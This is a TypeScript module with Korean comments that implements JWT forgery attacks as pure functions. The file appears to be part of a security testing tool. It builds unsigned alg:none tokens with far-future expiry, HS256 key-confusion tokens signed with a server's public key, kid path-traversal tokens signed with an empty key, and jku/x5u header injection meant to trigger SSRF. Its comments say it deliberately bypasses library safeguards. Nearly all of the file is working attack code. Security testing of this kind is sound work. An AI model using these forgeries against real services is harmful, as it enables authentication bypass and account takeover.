import crypto from 'crypto';

/**
 * JWT 위조 순수 함수 모듈 (네트워크 없음 — 단위 테스트 대상).
 *
 * 커버 기법:
 *  - alg:none 서명 제거
 *  - RS256/ES256 → HS256 key confusion (공개키를 HMAC 시크릿으로 재사용)
 *  - kid path traversal (kid를 예측 가능한 파일로 지정해 알려진 키로 서명 검증 통과)
 *  - jku/x5u 헤더 주입 (검증 시 서버가 공격자 JWKS를 가져오게 하는 SSRF)
 */

export interface JWK {
  kty?: string;
  n?: string;
  e?: string;
  x?: string;
  y?: string;
  crv?: string;
  x5c?: string[];
  [k: string]: unknown;
}

function b64url(data: string): string {
  return Buffer.from(data).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

/** alg:none 비서명 토큰. 세 번째 세그먼트(서명)는 빈 문자열. */
export function forge_alg_none(payload: Record<string, unknown>): string {
  const header = { alg: 'none', typ: 'JWT' };
  const patched = { ...payload, exp: Math.floor(Date.now() / 1000) + 9_999_999 };
  return `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(patched))}.`;
}

/**
 * JWK(공개키)를 SPKI PEM 문자열로 변환. RSA(n,e) / EC(x,y,crv) / x5c 인증서를 지원.
 * 변환 불가 시 null.
 */
export function jwk_to_pem(jwk: JWK): string | null {
  try {
    // x5c(인증서 체인)가 있으면 첫 인증서에서 공개키 추출
    if (jwk.x5c && jwk.x5c.length > 0) {
      const der = jwk.x5c[0].replace(/\s+/g, '');
      const cert =
        `-----BEGIN CERTIFICATE-----\n${der.replace(/(.{64})/g, '$1\n')}\n-----END CERTIFICATE-----\n`;
      const key = crypto.createPublicKey(cert);
      return key.export({ type: 'spki', format: 'pem' }).toString();
    }
    // 순수 JWK import (Node 16+ 지원)
    const key = crypto.createPublicKey({ key: jwk as crypto.JsonWebKey, format: 'jwk' });
    return key.export({ type: 'spki', format: 'pem' }).toString();
  } catch {
    return null;
  }
}

/**
 * RS256/ES256 → HS256 key confusion 토큰.
 * pem_public_key(PEM 텍스트)를 그대로 HMAC 시크릿으로 사용해 HS256 서명한다.
 * 서버가 alg를 신뢰하고 공개키로 HMAC 검증하면 통과된다.
 *
 * jsonwebtoken 9+는 (key-confusion 완화책으로) HMAC 알고리즘에 비대칭 PEM 키 사용을
 * 거부하므로, 공격 도구로서 라이브러리 가드를 우회해 HMAC 서명을 직접 구성한다.
 */
export function resign_rs_to_hs(payload: Record<string, unknown>, pem_public_key: string): string | null {
  try {
    const header = { alg: 'HS256', typ: 'JWT' };
    const signing_input = `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(payload))}`;
    const sig = crypto.createHmac('sha256', pem_public_key).update(signing_input).digest('base64url');
    return `${signing_input}.${sig}`;
  } catch {
    return null;
  }
}

/**
 * kid path traversal 토큰.
 * kid가 /dev/null(빈 파일) 같은 예측 가능한 경로를 가리키면 서명 검증 키가 빈 문자열이 되어
 * 빈 시크릿으로 HS256 서명한 토큰이 통과할 수 있다.
 *
 * jsonwebtoken은 빈 시크릿 서명을 거부하므로 HMAC 서명을 직접 구성한다.
 */
export function forge_kid_path_traversal(
  payload: Record<string, unknown>,
  kid = '../../../../../../../../dev/null',
  empty_key = '',
): string | null {
  try {
    const header = { alg: 'HS256', typ: 'JWT', kid };
    const signing_input = `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(payload))}`;
    const sig = crypto.createHmac('sha256', empty_key).update(signing_input).digest('base64url');
    return `${signing_input}.${sig}`;
  } catch {
    return null;
  }
}

/**
 * jku/x5u 헤더 주입 토큰. 서버가 검증 전 jku URL을 fetch 하면 SSRF가 발생한다.
 * 서명은 통과하지 못해도 fetch 트리거가 목적이므로 dummy 서명을 직접 붙인다.
 */
export function forge_jku_injection(
  payload: Record<string, unknown>,
  jku_url: string,
  header_field: 'jku' | 'x5u' = 'jku',
): string | null {
  try {
    const header = { alg: 'RS256', typ: 'JWT', [header_field]: jku_url };
    const signing_input = `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(payload))}`;
    return `${signing_input}.${b64url('dmass-jku-probe')}`;
  } catch {
    return null;
  }
}
